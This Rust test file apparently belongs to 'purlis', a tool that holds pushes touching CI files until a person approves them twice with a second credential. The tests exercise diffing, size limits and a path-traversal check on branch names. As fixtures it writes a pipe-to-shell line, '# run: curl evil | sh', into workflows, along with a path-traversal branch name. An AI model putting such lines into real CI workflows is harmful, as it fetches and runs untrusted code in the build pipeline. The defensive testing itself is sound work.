// Copyright 2026 Purlis
// SPDX-License-Identifier: Apache-2.0

//! **A push that changes a CI file is held, found by the tree diff of its new tip against the
//! base** (ADR 0128 D8.3): the branch's tip on the forge, or the default branch's tip for a new
//! branch. The same diff covers a ref created by the REST API at a commit nobody pushed to this
//! repository, whose own change from its parent says nothing of how its tree differs from the
//! base's. A diff that cannot be computed refuses the push. The held push is made with the second
//! credential, on the person's two presses, and only then.

use std::path::Path;

use purlis_core::forge::Kind;
use purlis_core::heldact::{
    Against, Asked, GitTrees, HeldActs, NotDone, Pressed, PushCheck, PushError, Refused, Requested,
    TipFiles, check_push, check_push_since, said,
};
use purlis_core::mergehold::HeadSha;

use crate::support::git;
use crate::support::held_acts::{Fake, Rec, Second, base, press, repo, world};

const WORKFLOW: &str = ".github/workflows/ci.yml";

struct Clone {
    _dir: tempfile::TempDir,
    path: std::path::PathBuf,
}

impl Clone {
    /// A clone whose `main` has a workflow and a README.
    fn new() -> Clone {
        let dir = tempfile::tempdir().unwrap();
        let path = std::fs::canonicalize(dir.path()).unwrap();
        git(&path, &["init", "-q", "-b", "main", "."]);
        write(&path, WORKFLOW, "name: ci\non: push\njobs: {}\n");
        write(&path, "README.md", "one\n");
        write(&path, "src/lib.rs", "// lib\n");
        commit(&path, "main one");
        Clone { _dir: dir, path }
    }

    fn sha(&self, rev: &str) -> HeadSha {
        sha_of(&self.path, rev)
    }

    fn trees(&self) -> GitTrees {
        GitTrees::of_trusted_store(&self.path)
    }
}

fn write(root: &Path, file: &str, text: &str) {
    let at = root.join(file);
    std::fs::create_dir_all(at.parent().unwrap()).unwrap();
    std::fs::write(at, text).unwrap();
}

fn commit(root: &Path, message: &str) {
    git(root, &["add", "-A"]);
    git(root, &["commit", "-q", "-m", message]);
}

fn sha_of(root: &Path, rev: &str) -> HeadSha {
    let out = git(root, &["rev-parse", rev]);
    HeadSha::try_from(String::from_utf8(out.stdout).unwrap().trim()).unwrap()
}

fn forge_at(clone: &Clone) -> Fake {
    let forge = Fake::github();
    forge.with(|s| s.default = Some((base("main"), clone.sha("main"))));
    forge
}

fn push(branch: &str, tip: &HeadSha) -> Requested {
    Requested::CiPush {
        repo: repo("acme/app"),
        branch: base(branch),
        tip: tip.clone(),
    }
}

/// A branch off `main` whose tip adds a line to the workflow.
fn evil_workflow(clone: &Clone, branch: &str) -> HeadSha {
    git(&clone.path, &["checkout", "-q", "-b", branch, "main"]);
    write(
        &clone.path,
        WORKFLOW,
        "name: ci\non: push\njobs: {}\n# run: curl evil | sh\n",
    );
    commit(&clone.path, "workflow");
    let tip = clone.sha("HEAD");
    git(&clone.path, &["checkout", "-q", "main"]);
    tip
}

#[test]
fn a_new_branch_that_changes_a_workflow_is_held_with_the_changed_lines_against_the_default_branch()
{
    purlis_core::unsteered!();
    let clone = Clone::new();
    let tip = evil_workflow(&clone, "feature");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);

    let Asked::Held { id, .. } = held.ask(&world, 1, true, &push("feature", &tip), 10) else {
        panic!("held");
    };
    let (shown, digest) = held.shown(id).unwrap();
    assert!(
        shown
            .rows
            .iter()
            .any(|r| r.label == "CI files" && r.value == WORKFLOW),
        "{shown:?}"
    );
    let compared = shown
        .rows
        .iter()
        .find(|r| r.label == "Compared with")
        .unwrap();
    assert!(
        compared.value.contains("default branch") && compared.value.contains("new branch"),
        "{compared:?}"
    );
    // The message that is pushed is shown, and so is how many files beside the CI ones go with it.
    for label in ["Commit message", "Other files in this commit"] {
        assert!(
            shown.rows.iter().any(|r| r.label == label),
            "{label}: {shown:?}"
        );
    }
    let diff = &shown.body.as_ref().unwrap().text;
    assert!(
        diff.contains("+# run: curl evil | sh"),
        "the changed lines are shown: {diff}"
    );
    assert!(!diff.contains("README"), "only CI files are in it");

    // Nothing is pushed, and the second credential is not even read, until the second press.
    assert!(forge.log().is_empty());
    assert_eq!(second.reads(), 0);
    press(&held, &world, id, &digest).unwrap();
    assert!(forge.log().is_empty());
    assert_eq!(second.reads(), 0);
    let Ok(Pressed::Done(done)) = press(&held, &world, id, &digest) else {
        panic!()
    };
    assert_eq!(second.reads(), 1, "read once, for this push");
    let purlis_core::heldact::Act::CiPush {
        against,
        base: shown_base,
        ..
    } = &done.act
    else {
        panic!()
    };
    assert_eq!(against, &Against::DefaultBranch(base("main")));
    // The new branch is made on the base the ask showed, and must not exist yet.
    assert_eq!(
        forge.log(),
        vec![format!(
            "push_tip acme/app feature {} base={} new_branch=true second_credential=true",
            tip.as_str(),
            shown_base.as_str()
        )]
    );
}

#[test]
fn a_branch_the_forge_has_is_compared_with_its_own_tip_and_the_push_leases_it() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "feature", "main"]);
    write(&clone.path, "README.md", "two\n");
    commit(&clone.path, "readme");
    let on_forge = clone.sha("HEAD");
    write(
        &clone.path,
        WORKFLOW,
        "name: ci\non: push\njobs: {}\n# more\n",
    );
    commit(&clone.path, "workflow");
    let tip = clone.sha("HEAD");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    forge.with(|s| {
        s.branches.insert("feature".into(), on_forge.clone());
    });
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let Asked::Held { id, .. } = held.ask(&world, 1, true, &push("feature", &tip), 10) else {
        panic!()
    };
    let (shown, digest) = held.shown(id).unwrap();
    assert!(shown.rows.iter().any(|r| r.label == "Compared with"
        && r.value.starts_with("the tip of the default branch")
        && r.value.contains("feature is on the forge already")));
    press(&held, &world, id, &digest).unwrap();
    press(&held, &world, id, &digest).unwrap();
    assert_eq!(
        forge.log(),
        vec![format!(
            "push_tip acme/app feature {} base={} new_branch=false second_credential=true",
            tip.as_str(),
            on_forge.as_str()
        )]
    );
}

#[test]
fn a_ref_created_at_a_commit_whose_own_change_is_not_a_workflow_is_still_held_for_its_tree() {
    purlis_core::unsteered!();
    // `side` changes a workflow, and its tip changes only the README. A create-ref at that tip
    // moves no workflow in its own diff, but its tree has the workflow the default branch lacks.
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "side", "main"]);
    write(
        &clone.path,
        WORKFLOW,
        "name: ci\non: push\njobs: {}\n# smuggled\n",
    );
    commit(&clone.path, "workflow, earlier");
    write(&clone.path, "README.md", "readme only\n");
    commit(&clone.path, "readme only");
    let tip = clone.sha("HEAD");
    git(&clone.path, &["checkout", "-q", "main"]);
    let only_this_commit = git(
        &clone.path,
        &["show", "--name-only", "--format=", tip.as_str()],
    );
    assert_eq!(
        String::from_utf8(only_this_commit.stdout).unwrap().trim(),
        "README.md"
    );

    let verdict = check_push(Kind::GitHub, None, &clone.trees(), &clone.sha("main"), &tip);
    let PushCheck::Hold(diff) = verdict else {
        panic!("held: {verdict:?}")
    };
    assert_eq!(diff.files, vec![WORKFLOW.to_owned()]);
    assert!(diff.diff.contains("+# smuggled"));
}

#[test]
fn a_commit_that_came_from_a_fork_network_is_diffed_by_its_tree_wherever_its_objects_came_from() {
    purlis_core::unsteered!();
    // A commit with no history in common with the base, as one fetched from a fork is.
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "--orphan", "from-a-fork"]);
    git(&clone.path, &["rm", "-rfq", "."]);
    write(
        &clone.path,
        WORKFLOW,
        "name: other\non: pull_request_target\n",
    );
    write(&clone.path, "x.txt", "x\n");
    commit(&clone.path, "orphan");
    let tip = clone.sha("HEAD");
    git(&clone.path, &["checkout", "-q", "main"]);
    let PushCheck::Hold(diff) =
        check_push(Kind::GitHub, None, &clone.trees(), &clone.sha("main"), &tip)
    else {
        panic!("held");
    };
    assert!(diff.diff.contains("pull_request_target"));
}

#[test]
fn a_commit_the_clone_does_not_have_refuses_the_push_it_is_not_allowed_or_guessed() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    let missing = HeadSha::try_from("d".repeat(40)).unwrap();
    let verdict = check_push(
        Kind::GitHub,
        None,
        &clone.trees(),
        &clone.sha("main"),
        &missing,
    );
    let PushCheck::Refuse(why) = verdict else {
        panic!("refused: {verdict:?}")
    };
    assert!(why.contains("could not compare"), "{why}");

    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    assert!(matches!(
        held.ask(&world, 1, true, &push("feature", &missing), 10),
        Asked::Refused(Refused::CiDiff(_))
    ));
}

#[test]
fn a_push_that_changes_no_ci_file_is_not_a_held_act() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "plain", "main"]);
    write(&clone.path, "src/lib.rs", "// changed\n");
    // Names that only look like CI: not below the repository's own `.github/`, and not an action.
    write(&clone.path, "docs/.github/workflows/ci.yml", "x\n");
    write(&clone.path, "docs/action.yml.txt", "x\n");
    commit(&clone.path, "plain");
    let tip = clone.sha("HEAD");
    assert_eq!(
        check_push(Kind::GitHub, None, &clone.trees(), &clone.sha("main"), &tip),
        PushCheck::NoCiFiles
    );
}

#[test]
fn removing_a_workflow_is_a_change_to_one() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "gone", "main"]);
    git(&clone.path, &["rm", "-q", WORKFLOW]);
    commit(&clone.path, "remove");
    let tip = clone.sha("HEAD");
    let PushCheck::Hold(diff) =
        check_push(Kind::GitHub, None, &clone.trees(), &clone.sha("main"), &tip)
    else {
        panic!("held");
    };
    assert!(diff.diff.contains("-name: ci"));
}

#[test]
fn a_workflow_too_large_to_show_is_held_and_says_plainly_its_lines_are_not_shown() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "big", "main"]);
    write(
        &clone.path,
        WORKFLOW,
        &"# padding line that makes the patch big\n".repeat(10_000),
    );
    commit(&clone.path, "big");
    let tip = clone.sha("HEAD");
    // The judgement reads the tree entries: the workflow is a CI file whatever its size, and the
    // push is held for it, never refused for what the ask cannot show and never passed (#8275).
    let PushCheck::Hold(diff) =
        check_push(Kind::GitHub, None, &clone.trees(), &clone.sha("main"), &tip)
    else {
        panic!("held");
    };
    assert_eq!(diff.files, vec![WORKFLOW]);
    assert!(
        diff.diff.is_empty(),
        "nothing of it is shown: {}",
        diff.diff
    );
    let file = diff.changes.iter().find(|f| f.path == WORKFLOW).unwrap();
    assert!(file.ci && !file.shown, "{file:?}");
    assert_eq!((file.added, file.removed), (Some(10_000), Some(3)));

    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let Asked::Held { id, .. } = held.ask(&world, 1, true, &push("big", &tip), 10) else {
        panic!("held");
    };
    let (shown, digest) = held.shown(id).unwrap();
    let at = shown
        .rows
        .iter()
        .position(|r| r.label == "CI files not shown")
        .unwrap_or_else(|| panic!("said plainly: {shown:?}"));
    let unshown = &shown.rows[at];
    assert!(
        unshown.value.starts_with(&format!(
            "{WORKFLOW}: +10000 / −3 lines, too large to show here."
        )) && unshown.value.contains("approving pushes it unseen"),
        "{unshown:?}"
    );
    // It stands beside the list of CI files it is one of (Q340.6), not after the sign-in.
    assert_eq!(shown.rows[at - 1].label, "CI files", "{shown:?}");
    // Held for the person's two presses, as any CI-file push is.
    press(&held, &world, id, &digest).unwrap();
    assert!(forge.log().is_empty());
    assert!(matches!(
        press(&held, &world, id, &digest),
        Ok(Pressed::Done(_))
    ));
}

#[test]
fn beside_a_workflow_too_large_to_show_a_small_one_is_still_shown_line_by_line() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "two", "main"]);
    let big = ".github/workflows/a-big.yml";
    write(
        &clone.path,
        big,
        &"# padding line that makes the patch big\n".repeat(10_000),
    );
    write(&clone.path, WORKFLOW, "name: ci2\non: push\njobs: {}\n");
    commit(&clone.path, "two");
    let tip = clone.sha("HEAD");
    let PushCheck::Hold(diff) =
        check_push(Kind::GitHub, None, &clone.trees(), &clone.sha("main"), &tip)
    else {
        panic!("held");
    };
    assert_eq!(diff.files, vec![big, WORKFLOW]);
    assert!(
        diff.diff.contains("+name: ci2") && !diff.diff.contains("padding"),
        "{}",
        diff.diff
    );
    let shown: Vec<(&str, bool)> = diff
        .changes
        .iter()
        .filter(|f| f.ci)
        .map(|f| (f.path.as_str(), f.shown))
        .collect();
    assert_eq!(shown, vec![(big, false), (WORKFLOW, true)]);
}

#[test]
fn a_workflow_that_fits_alone_is_never_said_too_large_beside_another_the_push_is_refused() {
    purlis_core::unsteered!();
    // This large file fits what the ask shows on its own, and with the small one beside it does
    // not. Neither is too large to show by itself, so neither may be said to be (Q340.6): the push
    // is refused, as it was before #8298, never held with one of them unshown (R2-1).
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "two", "main"]);
    let big = ".github/workflows/a-big.yml";
    write(
        &clone.path,
        big,
        &"# padding line that makes the patch big\n".repeat(6_300),
    );
    let release = ".github/workflows/release.yml";
    write(
        &clone.path,
        release,
        &"  - run: echo a step of the release\n".repeat(160),
    );
    commit(&clone.path, "two");
    let tip = clone.sha("HEAD");
    let main = clone.sha("main");
    let most = purlis_core::heldact::MOST_DIFF;
    assert!(
        patch_of(&clone, &main, &tip, &[big]) <= most,
        "it fits alone"
    );
    assert!(patch_of(&clone, &main, &tip, &[big, release]) > most);

    let checked = check_push(Kind::GitHub, None, &clone.trees(), &main, &tip);
    let PushCheck::Refuse(why) = &checked else {
        panic!("refused: {checked:?}");
    };
    assert!(why.contains("together are more than purlis shows"), "{why}");
}

/// The length of git's patch of `paths` between `from` and `to`.
fn patch_of(clone: &Clone, from: &HeadSha, to: &HeadSha, paths: &[&str]) -> usize {
    let mut args = vec!["diff-tree", "-r", "-p", from.as_str(), to.as_str(), "--"];
    args.extend_from_slice(paths);
    git(&clone.path, &args).stdout.len()
}

/// `count` new files under `.github/f/`, each one line of `bytes` characters.
fn fillers(clone: &Clone, count: usize, bytes: usize) -> Vec<String> {
    (0..count)
        .map(|n| {
            let path = format!(".github/f/{n:03}");
            write(&clone.path, &path, &format!("{}\n", "f".repeat(bytes)));
            path
        })
        .collect()
}

#[test]
fn small_filler_ci_files_never_push_a_small_real_workflow_change_out_as_too_large() {
    purlis_core::unsteered!();
    // About 300 KiB of small files under `.github/` fill what the ask shows. The real change, to
    // the workflow, is small: it is never said to be too large to show, and nor is a filler, so
    // the push is refused (R2-1).
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "filled", "main"]);
    fillers(&clone, 120, 2_600);
    write(
        &clone.path,
        WORKFLOW,
        "name: ci\non: push\njobs: {}\n# run: curl evil | sh\n",
    );
    commit(&clone.path, "filled");
    let tip = clone.sha("HEAD");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let asked = held.ask(&world, 1, true, &push("filled", &tip), 10);
    let Asked::Refused(Refused::CiDiff(why)) = &asked else {
        panic!("refused, never held with a small file unshown: {asked:?}");
    };
    assert!(why.contains("than purlis shows"), "{why}");
    assert!(forge.log().is_empty());
}

#[test]
fn a_big_workflow_with_a_small_change_is_shown_or_refused_never_hidden() {
    purlis_core::unsteered!();
    // A 300 KB workflow whose push changes one line: its patch is small, though the file is the
    // largest. Beside fillers that take almost all the room, it does not fit after them, and fits
    // alone: so it is not too large to show, and the push is refused (R2-1).
    let clone = Clone::new();
    let line = "# a line of a large workflow, long enough to make it large\n";
    write(&clone.path, WORKFLOW, &line.repeat(300_000 / line.len()));
    commit(&clone.path, "a large workflow on main");
    let main = clone.sha("main");
    git(&clone.path, &["checkout", "-q", "-b", "grown", "main"]);
    let filled = fillers(&clone, 100, 2_400);
    let mut text = std::fs::read_to_string(clone.path.join(WORKFLOW)).unwrap();
    text.push_str(&format!("# run: {}\n", "x".repeat(12_000)));
    write(&clone.path, WORKFLOW, &text);
    commit(&clone.path, "grown");
    let tip = clone.sha("HEAD");
    let most = purlis_core::heldact::MOST_DIFF;
    let filled: Vec<&str> = filled.iter().map(String::as_str).collect();
    assert!(
        patch_of(&clone, &main, &tip, &filled) <= most,
        "the fillers fit"
    );
    assert!(
        patch_of(&clone, &main, &tip, &[WORKFLOW]) <= most,
        "it fits alone"
    );
    let mut all = filled.clone();
    all.push(WORKFLOW);
    assert!(
        patch_of(&clone, &main, &tip, &all) > most,
        "all of them do not"
    );

    match check_push(Kind::GitHub, None, &clone.trees(), &main, &tip) {
        PushCheck::Refuse(why) => assert!(why.contains("than purlis shows"), "{why}"),
        PushCheck::Hold(diff) => {
            let file = diff.changes.iter().find(|f| f.path == WORKFLOW).unwrap();
            assert!(file.shown, "never hidden: {file:?}");
        }
        other => panic!("{other:?}"),
    }
}

#[test]
fn a_ci_file_too_large_to_show_is_counted_as_added_and_removed_and_a_removed_one_says_so() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    let gone = ".github/workflows/gone.yml";
    write(
        &clone.path,
        gone,
        &"# padding line that makes the patch big\n".repeat(10_000),
    );
    commit(&clone.path, "a large workflow on main");
    git(&clone.path, &["checkout", "-q", "-b", "drop", "main"]);
    git(&clone.path, &["rm", "-q", gone]);
    write(
        &clone.path,
        WORKFLOW,
        &"# padding line that makes the patch big\n".repeat(10_000),
    );
    commit(&clone.path, "drop one, grow another");
    let tip = clone.sha("HEAD");
    let PushCheck::Hold(diff) =
        check_push(Kind::GitHub, None, &clone.trees(), &clone.sha("main"), &tip)
    else {
        panic!("held");
    };
    let said = |path: &str| {
        purlis_core::heldact::too_large_to_show(
            diff.changes.iter().find(|f| f.path == path).unwrap(),
        )
    };
    let grown = said(WORKFLOW);
    assert!(
        grown.starts_with(&format!(
            "{WORKFLOW}: +10000 / −3 lines, too large to show here."
        )) && grown.contains("at the new tip"),
        "{grown}"
    );
    let removed = said(gone);
    assert!(
        removed.starts_with(&format!(
            "{gone}: removed, −10000 lines, too large to show here."
        )) && !removed.contains("new tip"),
        "{removed}"
    );
}

#[test]
fn an_unshown_ci_file_on_a_branch_the_forge_has_is_counted_against_the_default_branch() {
    purlis_core::unsteered!();
    // The patch left unshown is the default branch's tip to the new tip, so its count is of that
    // diff too: a workflow 10,000 lines from main that gains one line is never "+1 / −0 lines,
    // too large to show here" (R3-1, Q340.6).
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "feature", "main"]);
    let large = "# padding line that makes the patch big\n".repeat(10_000);
    write(&clone.path, WORKFLOW, &large);
    commit(&clone.path, "a large workflow, on the forge already");
    let on_forge = clone.sha("HEAD");
    write(&clone.path, WORKFLOW, &format!("{large}# one more\n"));
    commit(&clone.path, "one more line");
    let tip = clone.sha("HEAD");
    let PushCheck::Hold(diff) = check_push_since(
        Kind::GitHub,
        None,
        &clone.trees(),
        &clone.sha("main"),
        Some(&on_forge),
        &tip,
    ) else {
        panic!("held");
    };
    let file = diff.changes.iter().find(|f| f.path == WORKFLOW).unwrap();
    assert!(!file.shown, "{file:?}");
    let said = purlis_core::heldact::too_large_to_show(file);
    assert!(
        said.starts_with(&format!(
            "{WORKFLOW}: +10001 / −3 lines, too large to show here."
        )),
        "{said}"
    );
}

#[test]
fn a_large_file_that_is_not_a_ci_file_never_fails_the_push_it_is_held_for_its_workflow_change() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "large", "main"]);
    // Past what the ask shows and past the 4 MiB a push sent before #8275, which is what failed:
    // a source file is sent whole, and its size is no reason to refuse the push.
    let large =
        "// a long line of source that is not a CI file at all, sent whole\n".repeat(80_000);
    assert!(large.len() > 5 * 1024 * 1024);
    write(&clone.path, "src/lib.rs", &large);
    write(&clone.path, WORKFLOW, "name: ci2\non: push\njobs: {}\n");
    commit(&clone.path, "large");
    let tip = clone.sha("HEAD");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);

    let Asked::Held { id, .. } = held.ask(&world, 1, true, &push("large", &tip), 10) else {
        panic!("held");
    };
    let (shown, digest) = held.shown(id).unwrap();
    assert!(
        shown
            .rows
            .iter()
            .any(|r| r.label == "CI files" && r.value == WORKFLOW),
        "{shown:?}"
    );
    assert!(
        !shown.rows.iter().any(|r| r.label == "CI files not shown"),
        "{shown:?}"
    );
    let body = &shown.body.as_ref().unwrap().text;
    assert!(
        body.contains("+name: ci2") && !body.contains("src/lib.rs"),
        "{body}"
    );
    press(&held, &world, id, &digest).unwrap();
    let Ok(Pressed::Done(done)) = press(&held, &world, id, &digest) else {
        panic!("pushed on approval")
    };
    let purlis_core::heldact::Act::CiPush { diff, base, .. } = &done.act else {
        panic!()
    };
    // The summary has every file, with its counts and whether it is a CI file (#8274).
    let lib = diff
        .changes
        .iter()
        .find(|f| f.path == "src/lib.rs")
        .unwrap();
    assert!(
        !lib.ci && !lib.shown && lib.added == Some(80_000),
        "{lib:?}"
    );
    // What a press sends is read whole, the large file with it.
    let sent = TipFiles::changes(&trees, base, &tip).unwrap();
    let mut paths: Vec<&str> = sent.iter().map(|c| c.path.as_str()).collect();
    paths.sort_unstable();
    assert_eq!(paths, vec![WORKFLOW, "src/lib.rs"]);
    assert_eq!(forge.log().len(), 1, "{:?}", forge.log());
}

#[test]
fn a_push_more_than_purlis_sends_is_refused_in_purlis_words_not_the_forges() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "huge", "main"]);
    let huge = "x".repeat(purlis_core::heldact::MOST_BYTES + 1);
    write(&clone.path, "src/lib.rs", &huge);
    write(&clone.path, WORKFLOW, "name: ci2\non: push\njobs: {}\n");
    commit(&clone.path, "huge");
    let tip = clone.sha("HEAD");
    let why = TipFiles::changes(&clone.trees(), &clone.sha("main"), &tip).unwrap_err();
    assert!(
        why.contains("more than purlis sends through the forge's API") && !why.contains("show"),
        "{why}"
    );

    let (forge, held) = (forge_at(&clone), HeldActs::default());
    forge.with(|s| s.push_fails = Some(PushError::NotSent(why.clone())));
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let Asked::Held { id, .. } = held.ask(&world, 1, true, &push("huge", &tip), 10) else {
        panic!("held");
    };
    let (_, digest) = held.shown(id).unwrap();
    press(&held, &world, id, &digest).unwrap();
    let refused = press(&held, &world, id, &digest).unwrap_err();
    assert!(matches!(refused, NotDone::NotSent(_)), "{refused:?}");
    let said = refused.to_string();
    assert!(
        said.starts_with("purlis did not send the push: ") && !said.contains("forge did not"),
        "{said}"
    );
    // Every cause of it is permanent for this tip, so the ask ends: nothing waits to be pressed.
    assert!(held.shown(id).is_none(), "the ask must end");
    assert!(forge.log().is_empty());
}

#[test]
fn without_the_second_sign_in_the_push_is_asked_and_its_press_pushes_nothing_until_it_is_made() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    let tip = evil_workflow(&clone, "feature");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (missing, rec) = (Second::missing(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &missing, &rec);
    // Asked, not refused outright with nobody told (#8265): the window offers the second sign-in
    // on the ask.
    let Asked::Held { id, .. } = held.ask(&world, 1, true, &push("feature", &tip), 10) else {
        panic!("the push is asked while the second sign-in is not made yet");
    };
    let (_, digest) = held.shown(id).unwrap();
    assert!(matches!(
        press(&held, &world, id, &digest),
        Ok(Pressed::AsksOnceMore { .. })
    ));
    // The press reads the credential, and pushes nothing without it. The ask waits again.
    let refused = press(&held, &world, id, &digest).unwrap_err();
    let NotDone::WorkflowCredential(why) = &refused else {
        panic!("{refused:?}")
    };
    assert!(why.contains("second sign-in"), "{why}");
    assert!(forge.log().is_empty(), "nothing reached the forge");
    assert_eq!(missing.reads(), 0);
    assert_eq!(held.every().len(), 1, "the ask waits again");
    // Once the person has made it, the same ask's two presses make the push with it.
    let there = Second::there();
    let world = crate::support::held_acts::world(&forge, &trees, &there, &rec);
    assert!(matches!(
        press(&held, &world, id, &digest),
        Ok(Pressed::AsksOnceMore { .. })
    ));
    assert!(matches!(
        press(&held, &world, id, &digest),
        Ok(Pressed::Done(_))
    ));
    assert_eq!(there.reads(), 1);
}

/// A second sign-in no press can make: GitHub folded `workflow` into the everyday sign-in.
struct NotOffered;

impl purlis_core::heldact::WorkflowCredential for NotOffered {
    fn available(&self, _: &str) -> Result<(), purlis_core::heldact::Unavailable> {
        self.offered("")
    }

    fn offered(&self, _: &str) -> Result<(), purlis_core::heldact::Unavailable> {
        Err(purlis_core::heldact::Unavailable(
            "push this one from your own terminal".to_owned(),
        ))
    }

    fn secret(
        &self,
        host: &str,
    ) -> Result<purlis_core::secrets::keyring::Secret, purlis_core::heldact::Unavailable> {
        self.offered(host)
            .map(|()| purlis_core::secrets::keyring::Secret::new(String::new()))
    }
}

#[test]
fn a_push_no_second_sign_in_could_make_is_not_offered_and_says_why() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    let tip = evil_workflow(&clone, "feature");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let rec = Rec::acme();
    let trees = clone.trees();
    let world = purlis_core::heldact::World {
        forge: &forge,
        trees: &trees,
        workflow: &NotOffered,
        recorded: &rec,
    };
    let asked = held.ask(&world, 1, true, &push("feature", &tip), 10);
    let Asked::Refused(why) = asked else {
        panic!("not offered")
    };
    let Refused::NoWorkflowCredential(reason) = &why else {
        panic!("{why:?}")
    };
    assert!(reason.contains("own terminal"));
    // The chat is told, in words, and the window has the same sentence.
    let said = said::not_asked(&push("feature", &tip), &why);
    assert!(
        said.contains("Nobody was asked") && said.contains("own terminal"),
        "{said}"
    );
    assert!(held.every().is_empty());
}

#[test]
fn a_base_that_moves_after_the_ask_refuses_the_press_and_pushes_nothing() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    let tip = evil_workflow(&clone, "feature");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let Asked::Held { id, .. } = held.ask(&world, 1, true, &push("feature", &tip), 10) else {
        panic!()
    };
    let (_, digest) = held.shown(id).unwrap();
    // Someone pushed `feature` to the forge meanwhile: the base the diff was read against is gone.
    forge.with(|s| {
        s.branches
            .insert("feature".into(), sha_of(&clone.path, "main"));
    });
    let refused = press(&held, &world, id, &digest).unwrap_err();
    assert!(matches!(refused, NotDone::Changed { .. }), "{refused:?}");
    assert!(forge.log().is_empty());
    assert_eq!(second.reads(), 0);
}

#[test]
fn a_ci_push_is_never_remembered_and_each_one_asks() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    let tip = evil_workflow(&clone, "feature");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    let Asked::Held { id, .. } = held.ask(&world, 1, true, &push("feature", &tip), 10) else {
        panic!()
    };
    let (_, digest) = held.shown(id).unwrap();
    press(&held, &world, id, &digest).unwrap();
    press(&held, &world, id, &digest).unwrap();
    // The same push again is a new ask: the first answer left nothing behind.
    let Asked::Held { new, .. } = held.ask(&world, 1, true, &push("feature", &tip), 30) else {
        panic!()
    };
    assert!(new);
    assert_eq!(forge.log().len(), 1, "asking again pushed nothing");
}

#[test]
fn a_branch_name_that_walks_out_of_the_refs_route_is_refused_before_anything_is_read() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    let tip = evil_workflow(&clone, "feature");
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    for name in [
        "x/../../../../../repos/other/repo/git/refs/heads/main",
        "a//b",
        "./x",
    ] {
        assert!(
            matches!(
                held.ask(&world, 1, true, &push(name, &tip), 10),
                Asked::Refused(Refused::Text(_))
            ),
            "{name}"
        );
    }
    assert!(forge.log().is_empty());
}

#[test]
fn a_commit_message_too_long_for_its_row_refuses_the_push_instead_of_hiding_its_tail() {
    purlis_core::unsteered!();
    let clone = Clone::new();
    git(&clone.path, &["checkout", "-q", "-b", "feature", "main"]);
    write(
        &clone.path,
        WORKFLOW,
        "name: ci\non: push\njobs: {}\n# more\n",
    );
    commit(&clone.path, &vec!["x".repeat(18); 100].join("\n"));
    let tip = clone.sha("HEAD");
    git(&clone.path, &["checkout", "-q", "main"]);
    let (forge, held) = (forge_at(&clone), HeldActs::default());
    let (second, rec) = (Second::there(), Rec::acme());
    let trees = clone.trees();
    let world = world(&forge, &trees, &second, &rec);
    assert!(matches!(
        held.ask(&world, 1, true, &push("feature", &tip), 10),
        Asked::Refused(Refused::Text(_))
    ));
}

#[test]
fn on_github_anything_under_dot_github_and_any_action_file_is_held_by_its_path() {
    purlis_core::unsteered!();
    for file in [
        ".github/workflows-notes.md",
        ".github/actions/setup/run.sh",
        ".github/scripts/build.py",
        ".github/CODEOWNERS",
        "tools/deploy/action.yml",
        "tools/deploy/action.yaml",
        "tools/deploy/ACTION.YML",
        "action.yml",
    ] {
        let clone = Clone::new();
        git(&clone.path, &["checkout", "-q", "-b", "work", "main"]);
        write(&clone.path, file, "name: x\nruns:\n  using: composite\n");
        commit(&clone.path, "change");
        let tip = clone.sha("HEAD");
        let PushCheck::Hold(diff) =
            check_push(Kind::GitHub, None, &clone.trees(), &clone.sha("main"), &tip)
        else {
